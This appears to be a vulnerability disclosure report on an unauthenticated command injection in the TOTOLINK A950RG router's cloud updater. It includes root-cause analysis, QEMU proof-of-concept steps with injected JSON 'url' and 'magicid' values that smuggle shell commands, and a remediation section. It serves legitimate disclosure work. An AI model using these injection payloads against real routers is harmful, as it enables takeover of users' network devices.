# Report 05 — cloudupdate_check Update-Response Command Injection (A950RG)

| Field | Details |
|---|---|
| Vendor | TOTOLINK |
| Product | A950RG |
| Firmware | V4.1.2cu.5268_B20221104 |
| SHA-256 | `fcf25f006f30575abb7356f0dd4325c4c952bd77f76b98166fbeb0de6c3d2c4f` |
| Binary | `/bin/cloudupdate_check` |
| Function | `parse_upgserver_info` |
| CWE | CWE-78 / CWE-494 |
| Auth required | No — attacker must be able to supply or alter the update server's HTTP response (adjacent / on-path) |
| CVSS 3.1 | 8.0 — AV:A/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H (HIGH) |
| Firmware download | https://www.totolink.tw/support_view/A950RG |

## Summary

The A950RG cloud updater `/bin/cloudupdate_check` queries its update server over plain HTTP (`update.carystudio.com:80`, path `/device/upgrade/check`) and does not authenticate the response. The JSON fields `magicid` and `url` from the response are inserted unquoted into `echo %s > ...` shell commands. An attacker who can spoof or intercept this HTTP response (for example from the local network via DNS or ARP spoofing) can execute arbitrary shell commands in the context of the updater process. Under QEMU, the exact vendor binary sent its request to a loopback mock server; a benign response produced no side effect, while injected `url` and `magicid` values each executed a marker command.

## Root Cause

### Vulnerability — unauthenticated update response reaches a shell command

```
cloudupdate_check  --HTTP POST /device/upgrade/check-->  update.carystudio.com:80 (plain HTTP)
  <-- HTTP 200 {"magicid":"...","url":"...", ...}   (attacker-controlled when spoofed)
  -> parse_http_response        (0x00402b94)
  -> parse_upgserver_info       (0x00402830)
  -> sprintf("echo %s > /tmp/ActionMd5", magicid)   (template 0x00403a78)
  -> sprintf("echo %s > /tmp/DlFileUrl", url)       (template 0x00403a94)
  -> shell execution wrapper    (0x00401500)
```

- `init_host_config` (`0x00401b14`) sets the compiled default host `update.carystudio.com`, path `/device/upgrade/check` and port `80`; `connect_cloud` (`0x00402edc`) sends an HTTP/1.0 POST. There is no TLS and no signature check on the response.
- `parse_upgserver_info` reads `magicid` and `url` and formats them into the two command templates without quoting, escaping or validation.
- The updater is started by the web handler `setting/CloudSrvVersionCheck` (firmware version check in the web UI), which launches `cloudupdate_check &`. `/bin/sysconf` also contains a `cloudupdate_check -n &` invocation.

## PoC

### Environment

- Vendor firmware rootfs executed under QEMU user-mode in disposable, rootless private user/network/PID namespaces.
- A mock update server listens on loopback only and answers the updater's request; no real update server, router or external network was contacted.
- Hardware-only AP-MIB initialisation is bypassed in the disposable rootfs copy (no board NVRAM in QEMU). `connect_cloud`, `parse_http_response`, `parse_upgserver_info`, both command templates and the shell wrapper are unmodified.

### Step 1 — Updater request (observed)

```http
POST /device/upgrade/check HTTP/1.0
Host: update.carystudio.com:80
...
```

### Step 2 — Benign response (control)

```json
{"protocol":"3.0","mode":"1","magicid":"lab-marker","url":"http://127.0.0.1/firmware.bin"}
```

Neither marker file is created.

### Step 3 — Injected `url`

```json
{"protocol":"3.0","mode":"1","magicid":"lab-marker","url":";echo A950RG_CLOUD_URL_MARKER > /tmp/a950rg-cloud-url-marker;#"}
```

`/tmp/a950rg-cloud-url-marker` is created by the vendor shell.

### Step 4 — Injected `magicid`

```json
{"protocol":"3.0","mode":"1","magicid":";echo A950RG_CLOUD_MAGICID_MARKER > /tmp/a950rg-cloud-magicid-marker;#","url":"http://127.0.0.1/firmware.bin"}
```

`/tmp/a950rg-cloud-magicid-marker` is created by the vendor shell.

### Oracle scripts

| File | Purpose |
|---|---|
| `poc/repro_cloudupdate_check_qemu.py` | Runs the vendor updater against a loopback mock with the three responses above |

## Impact

- Arbitrary command execution on the router in the context of the updater process, triggered by a forged update-check response.
- An attacker on the same network segment (or any on-path position between the router and `update.carystudio.com`) can achieve this without credentials by spoofing DNS/ARP or intercepting the plain-HTTP connection.

**Preconditions:** the attacker can supply or alter the HTTP response to the update check; an update check must run (e.g. when the firmware-version check is used in the web UI).

## Validation

| Item | Status |
|---|---|
| Environment | QEMU user-mode, isolated namespaces (exact vendor binary) |
| Reproduction level | Component-level: real HTTP request/response between the vendor updater and a loopback mock |
| Network isolation | Loopback-only / private namespace |
| Controls | Benign response creates no marker |
| Data | Synthetic only |
| Physical device tested | No |
| Evidence artifacts | `poc/repro_cloudupdate_check_qemu.py` |

## Limitations

- Network-level interception (DNS/ARP spoofing) against a physical router was not performed; the attacker-controlled response was supplied by a loopback mock.
- The automatic update-check schedule and whether a check can occur without a user action in the web UI were not determined.
- The process privilege of the updater on a physical device was not verified (the emulator maps guest UID 0 to an unprivileged user).
- The emulator harness is not fully stable: a later rerun crashed before the HTTP exchange because of missing board hardware; the positive results above are from successful runs of the same harness.

## Remediation

1. Do not pass update-server data to a shell; write `magicid`/`url` to files with `fopen()`/`fwrite()` or use `execv()` with an argument vector.
2. Validate `magicid` (hex digest) and `url` (strict URL grammar) before use.
3. Use HTTPS with certificate validation for the update check and verify a vendor signature on update metadata and images.

## Credit

- Please credit: doanmanhducz (Dokja Doan)
